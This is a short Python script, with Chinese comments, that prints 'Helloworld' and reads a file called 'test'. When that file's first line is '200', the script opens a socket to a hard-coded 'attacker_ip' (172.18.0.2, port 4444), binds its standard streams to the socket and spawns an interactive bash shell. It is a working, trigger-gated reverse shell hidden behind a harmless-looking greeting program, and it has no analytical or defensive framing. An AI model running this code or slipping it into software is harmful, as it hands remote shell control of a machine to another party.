import os
import socket
import subprocess

def main():
    print("Helloworld")
    file_path = "test"
    try:
        # 读取第一行，忽略编码错误
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            first_line = f.readline().strip()  # strip() 去除换行、空格
	
        # 判断第一行内容是否为 200
        if first_line == "200":
            attacker_ip = "172.18.0.2"
            attacker_port = 4444
  	   
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((attacker_ip, attacker_port))

            os.dup2(s.fileno(), 0)
            os.dup2(s.fileno(), 1)
            os.dup2(s.fileno(), 2)
            subprocess.call(["python3", "-c", "import pty; pty.spawn('/bin/bash')"])

    except FileNotFoundError:
        print("test 文件不存在")
    except Exception as e:
        print(f"运行异常: {e}")

if __name__ == "__main__":
    main()
